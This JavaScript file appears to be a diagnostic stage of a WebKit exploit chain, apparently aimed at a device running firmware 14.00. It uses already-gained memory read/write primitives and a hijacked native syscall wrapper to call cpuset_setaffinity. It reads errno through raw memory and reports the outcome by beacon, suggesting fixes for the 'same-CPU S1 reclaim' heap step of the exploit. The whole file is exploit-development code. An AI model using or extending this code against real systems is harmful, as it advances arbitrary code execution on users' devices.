// Diagnose why cpuset_setaffinity returns -1 in WebKit (pin is the key to same-CPU S1 reclaim).
// pin is the LAST syscall; __error() returns &errno (not a syscall, doesn't disturb errno); read it in JS.
// getpid (prepended at slot 0) runs first, so errno reflects the pin.

const SYS_SETAFFINITY = 0x1e8;

function pin_sc(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function pin_errname(n) {
  const m = { 0: 'OK', 1: 'EPERM', 2: 'ENOENT', 3: 'ESRCH', 13: 'EACCES', 14: 'EFAULT', 22: 'EINVAL', 38: 'ENOSYS', 78: 'ENOSYS2' };
  return m[n] || ('errno=' + n);
}

let pst = null;

function poc_run() {
  const mask = malloc(16); for (let i = 0; i < 16; i++) write8(mask + i, 0); write8(mask, 1); // core0 only
  // cpuset_setaffinity(CPU_LEVEL_WHICH=3, CPU_WHICH_TID=1, id=-1(current), setsize=16, mask)
  const pin = pin_sc(SYS_SETAFFINITY, [3, 1, 0xffffffffffffffffn, 16, mask]);
  const err = { address: native_context.targets.errno_fn, args: [] };
  pst = {};
  return [pin, err];               // slots: 0 getpid, 1 pin, 2 err(&errno)
}

function poc_main() {
  if (!pst) { beacon('PIN', 'state missing'); flush_beacons(); return; }
  const pinRax = stage_view.getInt32(RESULT_OFF + 1 * 8, true);
  const errAddr = stage_view.getBigUint64(RESULT_OFF + 2 * 8, true);
  let errno = -1;
  try {
    const b = read_memory(errAddr, 4, 'PIN_ERRNO');
    errno = (b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0;
  } catch (e) { errno = -2; }
  beacon('PIN', `cpuset_setaffinity(3,1,-1,16,mask) rax=${pinRax} errno_addr=0x${errAddr.toString(16)} errno=${errno} (${pin_errname(errno)})`);
  flush_beacons();
  let v;
  if (pinRax === 0) v = 'PIN WORKS now (rax=0) — the earlier pin=-1 was a different arg set; use these args in net_s1_fix.';
  else if (errno === 1 || errno === 13) v = 'EPERM/EACCES: pinning is GATED in WebKit. Need a pin-free same-CPU reclaim (no nanosleep migration).';
  else if (errno === 22) v = 'EINVAL: wrong args (likely setsize). Retry with setsize=8, or real tid via thr_self.';
  else if (errno === 38 || errno === 78) v = 'ENOSYS: cpuset_setaffinity not implemented/renumbered on 14.00 — verify the syscall number.';
  else v = `rax=${pinRax} errno=${errno}: investigate.`;
  beacon('PIN', `VERDICT ${v}`);
  flush_beacons();
}
